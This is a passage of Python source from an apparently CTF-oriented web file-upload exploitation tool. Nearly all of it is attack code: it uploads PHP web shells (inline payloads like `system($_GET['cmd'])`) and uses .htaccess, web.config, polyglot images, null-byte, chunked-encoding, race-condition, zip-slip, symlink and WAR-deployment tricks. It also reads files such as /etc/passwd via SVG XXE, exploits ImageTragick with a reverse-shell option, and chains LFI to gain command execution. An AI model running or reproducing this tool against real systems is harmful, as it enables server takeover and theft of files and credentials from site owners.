        if self.server_type in ("jsp", "all"):
            shells.update(SHELLS_JSP)
        if self.server_type in ("cf", "all"):
            shells.update(SHELLS_CF)

        # Sort shells: try tiny/fast ones first for quicker RCE
        shell_order = ["tiny", "system", "gif_tiny", "gif_system", "png_tiny",
                       "png_system", "jpeg_tiny", "jpeg_system",
                       "passthru", "exec", "popen", "shell_exec"]
        sorted_shells = []
        for name in shell_order:
            if name in shells:
                sorted_shells.append((name, shells[name]))
        for name, content in shells.items():
            if name not in shell_order:
                sorted_shells.append((name, content))

        phase2_count = [0]
        total_p2 = len(accepted) * len(sorted_shells)

        def _try_shell(args_tuple):
            fname, best_ct, _, _ = args_tuple[0]
            sname, sbytes = args_tuple[1]
            if self.rce_found:
                return None
            if self.delay:
                time.sleep(self.delay)

            # Try the CT that worked in phase 1, plus image CTs
            cts_to_try = [best_ct]
            for extra_ct in ["image/jpeg", "image/gif", "image/png"]:
                if extra_ct != best_ct:
                    cts_to_try.append(extra_ct)

            for ct in cts_to_try[:3]:
                if self.rce_found:
                    return None
                try:
                    status, body, resp = self.upload(fname, sbytes, ct)
                except:
                    continue
                with accepted_lock:
                    phase2_count[0] += 1
                    if phase2_count[0] % 20 == 0:
                        progress(phase2_count[0], total_p2, "Shells")

                if not self.is_success(status, body):
                    continue

                server_name = self._process_upload_response(fname, body, resp)
                rce_ok, url, param, out = self.verify_rce(fname, server_name)
                if rce_ok:
                    return (fname, url, param, out, sname, ct)
            return None

        # Build work items: prioritize accepted filenames with exec extensions
        work = []
        for acc in accepted:
            for shell in sorted_shells:
                work.append((acc, shell))

        with ThreadPoolExecutor(max_workers=max_w) as pool:
            futures = {pool.submit(_try_shell, w): w for w in work}
            for f in as_completed(futures):
                if self.rce_found:
                    for rem in futures:
                        rem.cancel()
                    break
                r = f.result()
                if r:
                    fname, url, param, out, sname, ct = r
                    self.launch_shell(fname, url, param, out, sname, ct)
                    return fname, url
        print()

        # Phase 2 failed — provide guidance
        if accepted and not self.rce_found:
            warn("Files uploaded but no RCE — server may not execute uploaded files")
            if self.d:
                self.d.suggest(
                    f"Uploaded {len(accepted)} files but none executed. Try:\n"
                    "  1. --htaccess to make .jpg/.png execute as PHP\n"
                    "  2. --polyglot for valid image+PHP polyglots\n"
                    "  3. --char-inject for character injection bypasses\n"
                    "  4. --lfi to include uploaded files via LFI\n"
                    "  5. Check upload dir manually — may differ from default paths\n"
                    "  6. --svg-src upload.php to read source and find the real upload dir")
                # Print curl one-liners for manual verification
                print(f"\n{Y}  Manual verification commands:{W}")
                for a_fn, a_ct, _, _ in accepted[:5]:
                    for d in self.shell_dirs[:3]:
                        print(f"  {G}curl -s '{self.sm.target}{d}{os.path.basename(a_fn)}?cmd=id'{W}")

        fail("Matrix exhausted — no RCE")
        return None, None

    # ── MODULE: .htaccess ────────────────────────────────────────────────────

    def attack_htaccess(self):
        info(f"{'─' * 50}")
        info("MODULE: .htaccess Upload")
        info(f"{'─' * 50}")

        for i, payload in enumerate(HTACCESS_PAYLOADS):
            s, b, _ = self.upload(".htaccess", payload, "text/plain")
            if not self.is_success(s, b):
                # Try alternative content types
                for ct in ["application/octet-stream", "image/jpeg"]:
                    s, b, _ = self.upload(".htaccess", payload, ct)
                    if self.is_success(s, b):
                        break
            if self.is_success(s, b):
                ok(f".htaccess variant {i + 1} uploaded!")
                # Now upload a shell with image extension
                for sname, sbytes in {**SHELLS_PHP, **SHELLS_PHP_MAGIC}.items():
                    for ext in [".jpg", ".png", ".gif", ".txt", ".xxx"]:
                        fn = f"shell{ext}"
                        s2, b2, resp2 = self.upload(fn, sbytes, "image/jpeg")
                        if self.is_success(s2, b2):
                            server_name = self._process_upload_response(fn, b2, resp2)
                            rce_ok, url, param, out = self.verify_rce(fn, server_name)
                            if rce_ok:
                                self.launch_shell(fn, url, param, out, sname, "image/jpeg")
                                return fn, url
        fail(".htaccess attack failed")
        return None, None

    # ── MODULE: web.config (IIS) ─────────────────────────────────────────────

    def attack_webconfig(self):
        info(f"{'─' * 50}")
        info("MODULE: web.config Upload (IIS)")
        info(f"{'─' * 50}")

        s, b, _ = self.upload("web.config", WEBCONFIG, "text/xml")
        if self.is_success(s, b):
            ok("web.config uploaded!")
            # Try to access it
            for d in self.shell_dirs:
                url = f"{self.sm.target}{d}web.config?cmd=whoami"
                try:
                    r = self.sm.session.get(url, timeout=8)
                    if r.status_code == 200 and r.text.strip():
                        self.launch_shell("web.config", url.split("?")[0],
                                          "cmd", r.text.strip(), "webconfig", "text/xml")
                        return "web.config", url
                except:
                    pass
        fail("web.config attack failed")
        return None, None

    # ── MODULE: SVG XXE ──────────────────────────────────────────────────────

    # Common upload response messages — NOT file content
    UPLOAD_MESSAGES = [
        "file successfully uploaded", "successfully uploaded", "upload successful",
        "file uploaded", "uploaded successfully", "upload complete", "success",
        "file saved", "image uploaded", "avatar updated", "profile updated",
        "only images", "not allowed", "invalid", "extension not allowed",
        "file type not", "error", "forbidden", "denied", "too large",
    ]

    def _is_xxe_echoback(self, content, payload):
        """Detect if the response is just the uploaded SVG echoed back (XXE not processed)."""
        # If response still contains the DTD/ENTITY declarations, XXE was NOT processed
        if "<!ENTITY" in content or "<!DOCTYPE" in content:
            return True
        # If response contains the literal &xxe; unexpanded
        if "&xxe;" in content:
            return True
        # If response is basically the same as what we uploaded
        payload_str = payload.decode("utf-8", errors="replace")
        # Fuzzy match — if >80% of payload chars appear in response, it's echo-back
        if len(content) < len(payload_str) * 1.5 and len(content) > len(payload_str) * 0.5:
            overlap = sum(1 for c in payload_str if c in content)
            if overlap > len(payload_str) * 0.8:
                return True
        return False

    def _is_upload_message(self, content):
        """Check if content is just an upload success/error message, not actual file data."""
        cl = content.strip().lower()
        # Short responses that match common upload messages
        if len(cl) < 200:
            for msg in self.UPLOAD_MESSAGES:
                if msg in cl:
                    return True
        return False

    def _extract_xxe_content(self, response_text, variant_name):
        """Extract meaningful content from XXE response, stripping SVG wrapper."""
        text = response_text.strip()

        # If it's wrapped in SVG/XML tags, try to extract just the text content
        # The server might render the SVG and show the text node content
        if BS4_OK:
            try:
                soup = BeautifulSoup(text, "html.parser")
                # Look for <text> elements (SVG renders XXE content inside <text>)
                for tag in soup.find_all("text"):
                    inner = tag.get_text(strip=True)
                    if inner and len(inner) > 2:
                        return inner
                # Look for any text content in the page body
                body_text = soup.get_text(separator="\n", strip=True)
                if body_text:
                    # Remove common SVG/XML boilerplate
                    lines = [l for l in body_text.split("\n")
                             if l.strip() and "<?xml" not in l and "<svg" not in l.lower()
                             and "<!DOCTYPE" not in l and "<!ENTITY" not in l]
                    if lines:
                        return "\n".join(lines)
            except:
                pass

        # Regex fallback: extract content between SVG text tags
        m = re.search(r'<text[^>]*>([^<]+)</text>', text, re.S)
        if m:
            inner = m.group(1).strip()
            if inner and inner != "&xxe;":
                return inner

        # For php://filter base64 responses, look for base64 blob
        if variant_name == "php://filter":
            # Try to find a base64 string in the response
            b64_pattern = re.findall(r'[A-Za-z0-9+/]{20,}={0,2}', text)
            for b64 in b64_pattern:
                try:
                    decoded = base64.b64decode(b64).decode(errors="replace")
                    if len(decoded) > 5 and decoded.isprintable():
                        return decoded
                except:
                    pass
            # If the whole response looks like base64
            clean = re.sub(r'<[^>]+>', '', text).strip()
            try:
                decoded = base64.b64decode(clean.encode()).decode(errors="replace")
                if len(decoded) > 5:
                    return decoded
            except:
                pass

        return None

    def attack_svg_xxe_read(self, filepath):
        info(f"{'─' * 50}")
        info(f"MODULE: SVG XXE File Read → {filepath}")
        info(f"{'─' * 50}")

        for variant_name, payload in [
            ("file://", svg_xxe_file(filepath)),
            ("php://filter", svg_xxe_b64(filepath)),
        ]:
            s, b, _ = self.upload("xxe.svg", payload, "image/svg+xml")
            if not self.is_success(s, b):
                continue

            # Check TWO locations:
            # 1. Direct access to uploaded file (some servers process SVG)
            # 2. The page that displays the image (profile page / upload page)
            urls_to_check = []
            for d in self.shell_dirs:
                urls_to_check.append(f"{self.sm.target}{d}xxe.svg")
            # Also check the upload response itself — some apps render SVG inline
            # But NOT if the response is just "File successfully uploaded" etc.
            if b and not self._is_xxe_echoback(b, payload) and not self._is_upload_message(b):
                content = self._extract_xxe_content(b, variant_name)
                if content and not self._is_upload_message(content):
                    ok(f"XXE read success (in upload response) via {variant_name}!")
                    print(f"\n{G}--- {filepath} ---{W}\n{content[:2000]}")
                    if self.d:
                        self.d.record_xxe(filepath, content)
                    self._check_for_flags(content)
                    return content

            # Check the page where the image is displayed (profile page etc.)
            display_pages = []
            if self.sm.upload_page:
                display_pages.append(urljoin(self.sm.target, self.sm.upload_page))
            display_pages.append(self.sm.target + "/")
            for dp in display_pages:
                try:
                    r = self.sm.session.get(dp, timeout=8)
                    if r.status_code == 200 and not self._is_upload_message(r.text):
                        content = self._extract_xxe_content(r.text, variant_name)
                        if content and not self._is_xxe_echoback(content, payload) \
                                and not self._is_upload_message(content):
                            ok(f"XXE read success (in display page) via {variant_name}!")
                            print(f"\n{G}--- {filepath} ---{W}\n{content[:2000]}")
                            if self.d:
                                self.d.record_xxe(filepath, content)
                            self._check_for_flags(content)
                            return content
                except:
                    pass

            # Check direct access to uploaded SVG
            for url in urls_to_check:
                try:
                    r = self.sm.session.get(url, timeout=8)
                    if r.status_code == 200 and len(r.text.strip()) > 5:
                        # CRITICAL: Check if XXE was actually processed
                        if self._is_xxe_echoback(r.text, payload):
                            debug(f"XXE echo-back at {url} — SVG not processed server-side")
                            continue

                        content = self._extract_xxe_content(r.text, variant_name)
                        if content:
                            ok(f"XXE read success via {variant_name}!")
                            print(f"\n{G}--- {filepath} ---{W}\n{content[:2000]}")
                            if self.d:
                                self.d.record_xxe(filepath, content)
                            self._check_for_flags(content)
                            return content
                except:
                    pass

        fail("SVG XXE read failed (server does not process SVG XML server-side)")
        if self.d:
            self.d.suggest("SVG XXE failed — server serves SVG as static files without XML processing. "
                           "Try RCE-based attacks instead: --smart or --matrix")
        return None

    def _check_for_flags(self, content):
        """Search content for CTF flag patterns."""
        for pattern in [r'HTB\{[^}]+\}', r'THM\{[^}]+\}', r'FLAG\{[^}]+\}',
                        r'flag\{[^}]+\}', r'ctf\{[^}]+\}']:
            flags = re.findall(pattern, content, re.I)
            for flag in flags:
                pwn(f"FLAG: {flag}")
                if self.d:
                    self.d.record_flag(flag)

    def attack_svg_xxe_source(self, php_file):
        info(f"MODULE: SVG XXE Source Read → {php_file}")
        payload = svg_xxe_b64(php_file)
        s, b, _ = self.upload("xxe_src.svg", payload, "image/svg+xml")
        if not self.is_success(s, b):
            return None

        # Check upload response first (but NOT if it's just "File successfully uploaded")
        if b and not self._is_xxe_echoback(b, payload) and not self._is_upload_message(b):
            content = self._extract_xxe_content(b, "php://filter")
            if content and len(content) > 10 and not self._is_upload_message(content):
                ok(f"Source decoded from upload response: {php_file}")
                print(f"\n{G}--- {php_file} ---{W}\n{content[:2000]}")
                if self.d:
                    self.d.record_source(php_file, content)
                self._discover_upload_dirs_from_source(content)
                return content

        # Check display pages
        display_pages = []
        if self.sm.upload_page:
            display_pages.append(urljoin(self.sm.target, self.sm.upload_page))
        display_pages.append(self.sm.target + "/")
        for dp in display_pages:
            try:
                r = self.sm.session.get(dp, timeout=8)
                if r.status_code == 200 and not self._is_upload_message(r.text):
                    content = self._extract_xxe_content(r.text, "php://filter")
                    if content and len(content) > 10 and not self._is_xxe_echoback(content, payload) \
                            and not self._is_upload_message(content):
                        ok(f"Source decoded from display page: {php_file}")
                        print(f"\n{G}--- {php_file} ---{W}\n{content[:2000]}")
                        if self.d:
                            self.d.record_source(php_file, content)
                        self._discover_upload_dirs_from_source(content)
                        return content
            except:
                pass

        # Check direct SVG access
        for d in self.shell_dirs:
            url = f"{self.sm.target}{d}xxe_src.svg"
            try:
                r = self.sm.session.get(url, timeout=8)
                if r.status_code == 200 and r.text.strip():
                    if self._is_xxe_echoback(r.text, payload):
                        debug(f"XXE source echo-back at {url}")
                        continue
                    content = self._extract_xxe_content(r.text, "php://filter")
                    if content and len(content) > 10:
                        ok(f"Source decoded: {php_file}")
                        print(f"\n{G}--- {php_file} ---{W}\n{content[:2000]}")
                        if self.d:
                            self.d.record_source(php_file, content)
                        self._discover_upload_dirs_from_source(content)
                        return content
            except:
                pass

        fail(f"SVG XXE source read failed for {php_file}")
        return None

    def _discover_upload_dirs_from_source(self, source_code):
        """Extract upload directory paths from PHP source code."""
        for m in re.finditer(r"['\"]([./]*[\w]+/[\w/]*)['\"]", source_code):
            c = m.group(1)
            if any(x in c.lower() for x in
                   ["upload", "image", "file", "media", "avatar", "storage"]):
                new_dir = "/" + c.lstrip("./")
                if not new_dir.endswith("/"):
                    new_dir += "/"
                if new_dir not in self.shell_dirs:
                    self.shell_dirs.append(new_dir)
                    ok(f"Upload dir from source: {new_dir}")

    def attack_svg_xss(self):
        info("MODULE: SVG XSS Upload")
        s, b, _ = self.upload("xss.svg", SVG_XSS, "image/svg+xml")
        if self.is_success(s, b):
            ok("SVG XSS payload uploaded")
            for d in self.shell_dirs:
                url = f"{self.sm.target}{d}xss.svg"
                ok(f"XSS at: {url}")
            if self.d:
                self.d.record_vuln("Stored XSS", "SVG with onload handler uploaded", "MEDIUM")
            return True
        return False

    def attack_svg_ssrf(self, target_url):
        info(f"MODULE: SVG SSRF → {target_url}")
        s, b, _ = self.upload("ssrf.svg", svg_ssrf(target_url), "image/svg+xml")
        if self.is_success(s, b):
            ok("SVG SSRF payload uploaded")
            return True
        return False

    # ── MODULE: Race Condition ───────────────────────────────────────────────

    def attack_race(self, attempts=200):
        info(f"{'─' * 50}")
        info("MODULE: Race Condition")
        info(f"{'─' * 50}")

        found = [False]
        result = [None]
        fn = "shell.php"

        # Try multiple shell variants
        shells_to_try = [
            (SHELLS_PHP_MAGIC["gif_system"], "image/gif", "gif_system"),
            (SHELLS_PHP["tiny"], "application/x-php", "tiny"),
            (SHELLS_PHP["system"], "image/jpeg", "system"),
        ]

        for content, ct, sname in shells_to_try:
            found[0] = False
            result[0] = None

            def uploader():
                for _ in range(attempts):
                    if found[0]:
                        break
                    self.upload(fn, content, ct)
                    time.sleep(0.005)

            def accessor():
                for _ in range(attempts * 3):
                    if found[0]:
                        break
                    rce_ok, url, param, out = self.verify_rce(fn)
                    if rce_ok:
                        found[0] = True
                        result[0] = (url, param, out)
                        break
                    time.sleep(0.01)

            threads = []
            for _ in range(3):
                t = threading.Thread(target=uploader, daemon=True)
                threads.append(t)
                t.start()
            for _ in range(3):
                t = threading.Thread(target=accessor, daemon=True)
                threads.append(t)
                t.start()
            for t in threads:
                t.join(timeout=30)

            if result[0]:
                url, param, out = result[0]
                self.launch_shell(fn, url, param, out, sname, ct)
                if self.d:
                    self.d.filter_bypassed("Delete-After-Upload", "race condition")
                return fn, url

        fail("Race condition failed")
        return None, None

    # ── MODULE: Zip Slip ─────────────────────────────────────────────────────

    def attack_zip_slip(self):
        info(f"{'─' * 50}")
        info("MODULE: Zip Slip (Path Traversal)")
        info(f"{'─' * 50}")

        zip_data = make_zipslip()
        for ct in ["application/zip", "application/octet-stream",
                    "application/x-zip-compressed"]:
            s, b, _ = self.upload("evil.zip", zip_data, ct)
            if self.is_success(s, b):
                ok("Zip uploaded — checking for extracted shell...")
                rce_ok, url, param, out = self.verify_rce("shell.php")
                if rce_ok:
                    self.launch_shell("shell.php (zip slip)", url, param, out,
                                      "zip_slip", ct)
                    return "shell.php", url
        fail("Zip slip failed")
        return None, None

    # ── MODULE: Symlink Zip (NEW) ────────────────────────────────────────────

    def attack_symlink_zip(self, target_file="/etc/passwd"):
        info(f"{'─' * 50}")
        info(f"MODULE: Symlink Zip → {target_file}")
        info(f"{'─' * 50}")

        zip_data = make_symlink_zip(target_file)
        s, b, _ = self.upload("symlink.zip", zip_data, "application/zip")
        if self.is_success(s, b):
            ok("Symlink zip uploaded — checking for extracted symlink...")
            for d in self.shell_dirs:
                for name in ["symlink.txt", "symlink"]:
                    url = f"{self.sm.target}{d}{name}"
                    try:
                        r = self.sm.session.get(url, timeout=8)
                        if r.status_code == 200 and r.text.strip():
                            ok(f"Symlink read success!")
                            print(f"\n{G}--- {target_file} ---{W}\n{r.text[:2000]}")
                            if self.d:
                                self.d.record_xxe(f"symlink:{target_file}", r.text)
                                self.d.record_vuln("Symlink Zip File Read",
                                    f"Read {target_file} via symlink in uploaded zip", "HIGH")
                            return r.text
                    except:
                        pass
        fail("Symlink zip failed")
        return None

    # ── MODULE: WAR Deployment (NEW) ─────────────────────────────────────────

    def attack_war_deploy(self):
        info(f"{'─' * 50}")
        info("MODULE: WAR File Deployment (Tomcat/JBoss)")
        info(f"{'─' * 50}")

        war_data = make_war_file()
        app_name = "cmd"

        # Try uploading as .war
        for ct in ["application/x-war-archive", "application/java-archive",
                    "application/zip", "application/octet-stream"]:
            s, b, _ = self.upload(f"{app_name}.war", war_data, ct)
            if self.is_success(s, b):
                ok("WAR uploaded — checking deployment...")
                # Tomcat auto-deploys to /{app_name}/
                for base_path in [f"/{app_name}/", f"/{app_name}/cmd.jsp"]:
                    url = f"{self.sm.target}{base_path}"
                    test_url = f"{url}?cmd=id" if "jsp" in base_path else f"{url}cmd.jsp?cmd=id"
                    try:
                        r = self.sm.session.get(test_url, timeout=10)
                        if r.status_code == 200 and any(x in r.text for x in ["uid=", "root", "www-data"]):
                            shell_url = test_url.split("?")[0]
                            self.launch_shell(f"{app_name}.war", shell_url,
                                              "cmd", r.text.strip(), "war_deploy", ct)
                            return f"{app_name}.war", shell_url
                    except:
                        pass
                # Also check shell dirs
                rce_ok, url, param, out = self.verify_rce("cmd.jsp")
                if rce_ok:
                    self.launch_shell("cmd.war", url, param, out, "war_deploy", ct)
                    return "cmd.war", url
        fail("WAR deployment failed")
        return None, None

    # ── MODULE: ImageTragick ─────────────────────────────────────────────────

    def attack_imagetragick(self, cmd="id", read_file=None, revshell=None):
        info(f"{'─' * 50}")
        info("MODULE: ImageTragick (CVE-2016-3714)")
        info(f"{'─' * 50}")

        payloads = []

        # Command injection variant
        payloads.append(("imagetragick_rce", imagetragick_rce(cmd)))

        # Label file read variant (NEW)
        if read_file:
            payloads.append(("imagetragick_label", imagetragick_label_read(read_file)))
            payloads.append(("imagetragick_msl", imagetragick_ephemeral_read(read_file)))

        # Reverse shell variant (NEW)
        if revshell:
            ip, port = revshell.split(":")
            payloads.append(("imagetragick_revshell", imagetragick_revshell(ip, port)))

        for name, payload in payloads:
            for ext in [".mvg", ".svg", ".png", ".jpg", ".gif"]:
                for ct in ["image/svg+xml", "image/png", "image/jpeg", "image/gif"]:
                    fn = f"exploit{ext}"
                    s, b, resp = self.upload(fn, payload, ct)
                    if self.is_success(s, b):
                        ok(f"ImageTragick payload uploaded: {fn} ({name})")
                        if name == "imagetragick_rce":
                            # Check if command executed (response might contain output)
                            if any(x in b for x in ["uid=", "root", "www-data"]):
                                pwn(f"ImageTragick RCE in response!")
                                print(f"  Output: {b[:300]}")
                                if self.d:
                                    self.d.record_vuln("ImageTragick RCE",
                                        "Command executed via image processing", "CRITICAL")
                                return True
        fail("ImageTragick failed")
        return False

    # ── MODULE: PNG IDAT Polyglot (NEW) ──────────────────────────────────────

    def attack_png_polyglot(self):
        info(f"{'─' * 50}")
        info("MODULE: PNG IDAT Polyglot (valid PNG + PHP)")
        info(f"{'─' * 50}")

        for php_code, sname in [
            (b"<?=`$_GET[0]`?>", "png_idat_tiny"),
            (b"<?php system($_GET['cmd']); ?>", "png_idat_system"),
        ]:
            png = make_png_idat_polyglot(php_code)
            png_raw = make_png_idat_raw_polyglot(php_code)

            for data, variant in [(png, "idat"), (png_raw, "idat_raw")]:
                # Try various double-extension tricks
                for fn in [f"shell.php.png", f"shell.png.php",
                           f"shell.php%00.png", f"shell.php",
                           f"shell.phtml", f"shell.pht"]:
                    s, b, resp = self.upload(fn, data, "image/png")
                    if self.is_success(s, b):
                        ok(f"PNG polyglot uploaded: {fn} ({variant})")
                        server_name = self._process_upload_response(fn, b, resp)
                        rce_ok, url, param, out = self.verify_rce(fn, server_name)
                        if rce_ok:
                            self.launch_shell(fn, url, param, out,
                                              f"{sname}_{variant}", "image/png")
                            return fn, url

        # Also try after .htaccess
        info("Trying PNG polyglot + .htaccess combo...")
        for ht in HTACCESS_PAYLOADS[:2]:
            s, b, _ = self.upload(".htaccess", ht, "text/plain")
            if self.is_success(s, b):
                png = make_png_idat_raw_polyglot(b"<?=`$_GET[0]`?>")
                for ext in [".png", ".jpg", ".gif"]:
                    fn = f"shell{ext}"
                    s2, b2, resp2 = self.upload(fn, png, f"image/{ext[1:]}")
                    if self.is_success(s2, b2):
                        server_name = self._process_upload_response(fn, b2, resp2)
                        rce_ok, url, param, out = self.verify_rce(fn, server_name)
                        if rce_ok:
                            self.launch_shell(fn, url, param, out,
                                              "png_polyglot_htaccess", f"image/{ext[1:]}")
                            return fn, url

        fail("PNG polyglot attack failed")
        return None, None

    # ── MODULE: JPEG Polyglot ────────────────────────────────────────────────

    def attack_jpeg_polyglot(self):
        info("MODULE: JPEG Polyglot (valid JPEG + PHP)")

        for php_code, sname in [
            (b"<?=`$_GET[0]`?>", "jpeg_poly_tiny"),
            (b"<?php system($_GET['cmd']); ?>", "jpeg_poly_system"),
        ]:
            jpeg = make_jpeg_polyglot(php_code)

            for fn in ["shell.php.jpg", "shell.jpg.php",
                       "shell.php%00.jpg", "shell.php"]:
                s, b, resp = self.upload(fn, jpeg, "image/jpeg")
                if self.is_success(s, b):
                    ok(f"JPEG polyglot uploaded: {fn}")
                    server_name = self._process_upload_response(fn, b, resp)
                    rce_ok, url, param, out = self.verify_rce(fn, server_name)
                    if rce_ok:
                        self.launch_shell(fn, url, param, out, sname, "image/jpeg")
                        return fn, url

        fail("JPEG polyglot failed")
        return None, None

    # ── MODULE: GIF Polyglot ─────────────────────────────────────────────────

    def attack_gif_polyglot(self):
        info("MODULE: GIF Polyglot (valid GIF89a + PHP)")

        for php_code, sname in [
            (b"<?=`$_GET[0]`?>", "gif_poly_tiny"),
            (b"<?php system($_GET['cmd']); ?>", "gif_poly_system"),
        ]:
            gif = make_gif_polyglot(php_code)

            for fn in ["shell.php.gif", "shell.gif.php",
                       "shell.php%00.gif", "shell.php"]:
                s, b, resp = self.upload(fn, gif, "image/gif")
                if self.is_success(s, b):
                    ok(f"GIF polyglot uploaded: {fn}")
                    server_name = self._process_upload_response(fn, b, resp)
                    rce_ok, url, param, out = self.verify_rce(fn, server_name)
                    if rce_ok:
                        self.launch_shell(fn, url, param, out, sname, "image/gif")
                        return fn, url

        fail("GIF polyglot failed")
        return None, None

    # ── MODULE: Raw Null Byte in Multipart (NEW) ─────────────────────────────

    def attack_raw_null_byte(self):
        info(f"{'─' * 50}")
        info("MODULE: Raw Null Byte in Multipart Header")
        info(f"{'─' * 50}")

        for sname, sbytes in list(SHELLS_PHP.items())[:3]:
            for img in [".jpg", ".png", ".gif"]:
                # Raw \x00 in the filename bytes
                raw_fn = f"shell.php\x00{img}".encode("latin-1")
                s, b, resp = self.upload_raw_multipart(
                    f"shell.php{img}", sbytes, "image/jpeg",
                    raw_filename_bytes=raw_fn)
                if self.is_success(s, b):
                    ok(f"Raw null byte accepted! (shell.php\\x00{img})")
                    # Server may have stored as shell.php (truncated at null)
                    for fn_check in ["shell.php", f"shell.php{img}"]:
                        rce_ok, url, param, out = self.verify_rce(fn_check)
                        if rce_ok:
                            self.launch_shell(fn_check, url, param, out,
                                              sname, "image/jpeg")
                            return fn_check, url
        fail("Raw null byte failed")
        return None, None

    # ── MODULE: Chunked Transfer Encoding (NEW) ──────────────────────────────

    def attack_chunked(self):
        info(f"{'─' * 50}")
        info("MODULE: Chunked Transfer Encoding Bypass")
        info(f"{'─' * 50}")

        for sname, sbytes in [("system", SHELLS_PHP["system"]),
                               ("tiny", SHELLS_PHP["tiny"]),
                               ("gif_system", SHELLS_PHP_MAGIC["gif_system"])]:
            for fn in ["shell.php", "shell.phtml", "shell.php.jpg"]:
                s, b, resp = self.upload_chunked(fn, sbytes, "image/jpeg")
                if self.is_success(s, b):
                    ok(f"Chunked upload accepted: {fn}")
                    server_name = self._process_upload_response(fn, b, resp)
                    rce_ok, url, param, out = self.verify_rce(fn, server_name)
                    if rce_ok:
                        self.launch_shell(fn, url, param, out,
                                          f"chunked_{sname}", "image/jpeg")
                        return fn, url
        fail("Chunked encoding bypass failed")
        return None, None

    # ── MODULE: LFI Chaining (NEW) ───────────────────────────────────────────

    def attack_lfi_chain(self, uploaded_files=None):
        info(f"{'─' * 50}")
        info("MODULE: LFI Chaining (include uploaded file)")
        info(f"{'─' * 50}")

        # First upload a PHP shell with image extension/CT
        shells_uploaded = []
        for sname, sbytes in SHELLS_PHP_MAGIC.items():
            for fn in ["shell.jpg", "shell.png", "shell.gif"]:
                s, b, resp = self.upload(fn, sbytes, f"image/{fn.split('.')[1]}")
                if self.is_success(s, b):
                    shells_uploaded.append(fn)
                    server_name = self._process_upload_response(fn, b, resp)
                    if server_name:
                        shells_uploaded.append(server_name)
                    break
            if shells_uploaded:
                break

        if not shells_uploaded and uploaded_files:
            shells_uploaded = uploaded_files

        if not shells_uploaded:
            fail("Could not upload any file for LFI chaining")
            return None

        # Now try LFI inclusion
        target_url = self.sm.target
        test_paths = []
        for d in self.shell_dirs:
            for fn in shells_uploaded:
                test_paths.append(f"..{d}{fn}")
                test_paths.append(f"../..{d}{fn}")
                test_paths.append(f"../../..{d}{fn}")
                test_paths.append(f"{d}{fn}")

        # Also try disclosed paths
        if self.d:
            for dp in self.d.disclosed_paths:
                for fn in shells_uploaded:
                    test_paths.append(f"{dp}/{fn}")

        pages_to_test = ["/", "/index.php", "/home.php", "/page.php",
                         "/view.php", "/display.php", "/content.php"]

        if self.sm.upload_page:
            pages_to_test.insert(0, self.sm.upload_page)

        count = 0
        total = len(pages_to_test) * len(LFI_PARAMS) * len(test_paths)
        for page in pages_to_test:
            for param in LFI_PARAMS:
                for path in test_paths:
                    count += 1
                    if count % 200 == 0:
                        progress(count, total, "LFI")
                    url = f"{target_url}{page}?{param}={quote(path)}&cmd=id&0=id"
                    try:
                        r = self.sm.session.get(url, timeout=5)
                        if r.status_code == 200 and any(x in r.text for x in
                                ["uid=", "root", "www-data"]):
                            pwn(f"LFI inclusion works! {param}={path}")
                            shell_url = f"{target_url}{page}?{param}={quote(path)}"
                            self.launch_shell(f"LFI:{path}", shell_url,
                                              "cmd", r.text.strip()[:200],
                                              "lfi_chain", "lfi")
                            return path
                    except:
                        pass

        print()  # Clear progress line
        fail("LFI chaining failed")
        return None

    # ── MODULE: Error-Based Path Disclosure (NEW) ────────────────────────────

    def attack_error_disclosure(self):
        info(f"{'─' * 50}")
        info("MODULE: Error-Based Path Disclosure")
        info(f"{'─' * 50}")

        disclosed = []
        filenames = gen_error_filenames()

        for fn in filenames:
            s, b, _ = self.upload(fn, b"test", "image/jpeg")
            paths = ResponseParser.extract_error_paths(b)
            for p_item in paths:
                if p_item not in disclosed:
                    disclosed.append(p_item)
                    vuln(f"Path disclosed: {p_item}")
                    if self.d:
                        self.d.record_path(p_item, "error_disclosure")

                    # Convert to web directory and add to shell_dirs
                    # Try to extract the web root relative path
                    for webroot in ["/var/www/html", "/var/www", "/srv/http",
                                    "/usr/share/nginx/html", "/home", "/app"]:
                        if webroot in p_item:
                            rel = p_item[len(webroot):]
                            dirname = os.path.dirname(rel)
                            if dirname and dirname + "/" not in self.shell_dirs:
                                self.shell_dirs.append(dirname + "/")
                                ok(f"Added upload dir: {dirname}/")

        if disclosed:
            ok(f"Disclosed {len(disclosed)} paths")
            if self.d:
                self.d.record_vuln("Path Disclosure",
                    f"Error messages reveal server paths: {disclosed[:3]}", "LOW")
        else:
            info("No paths disclosed from error messages")
        return disclosed

    # ── MODULE: Directory Enumeration ────────────────────────────────────────

    def attack_dir_enum(self, wordlist=None):
        info(f"{'─' * 50}")
        info("MODULE: Upload Directory Enumeration")
        info(f"{'─' * 50}")

        dirs_to_check = list(DEFAULT_SHELL_DIRS)

        # Try to load external wordlist
        if wordlist:
            try:
                with open(wordlist) as f:
                    for line in f:
                        line = line.strip()
                        if line and not line.startswith("#"):
                            d = f"/{line.strip('/')}/"
                            if d not in dirs_to_check:
                                dirs_to_check.append(d)
                info(f"Loaded {len(dirs_to_check)} dirs from wordlist")
            except:
                warn(f"Could not load wordlist: {wordlist}")
        else:
            # Try common wordlist locations
            for wl_path in WORDLIST_PATHS:
                if os.path.exists(wl_path):
                    try:
                        count = 0
                        with open(wl_path) as f:
                            for line in f:
                                line = line.strip()
                                if line and not line.startswith("#"):
                                    # Focus on upload-related directories
                                    if any(kw in line.lower() for kw in
                                           ["upload", "file", "image", "media",
                                            "avatar", "content", "storage",
                                            "asset", "static", "public",
                                            "tmp", "temp", "data", "doc"]):
                                        d = f"/{line.strip('/')}/"
                                        if d not in dirs_to_check:
                                            dirs_to_check.append(d)
                                            count += 1
                        if count:
                            info(f"Added {count} dirs from {wl_path}")
                    except:
                        pass
                    break

        found_dirs = []
        total = len(dirs_to_check)
        for i, d in enumerate(dirs_to_check):
            if i % 20 == 0:
                progress(i, total, "DirEnum")
            url = f"{self.sm.target}{d}"
            try:
                r = self.sm.session.get(url, timeout=5)
                if r.status_code in [200, 403, 301, 302]:
                    found_dirs.append(d)
                    if d not in self.shell_dirs:
                        # Insert at FRONT — discovered dirs are most likely correct
                        self.shell_dirs.insert(0, d)
                    elif self.shell_dirs.index(d) > 5:
                        # Move to front if it was buried deep in the list
                        self.shell_dirs.remove(d)
                        self.shell_dirs.insert(0, d)
                    ok(f"Dir found (HTTP {r.status_code}): {url}", 2)
            except:
                pass
        print()

        ok(f"Found {len(found_dirs)} accessible directories")
        for d in found_dirs:
            print(f"    {G}→{W} {d}")

        if self.d:
            for d in found_dirs:
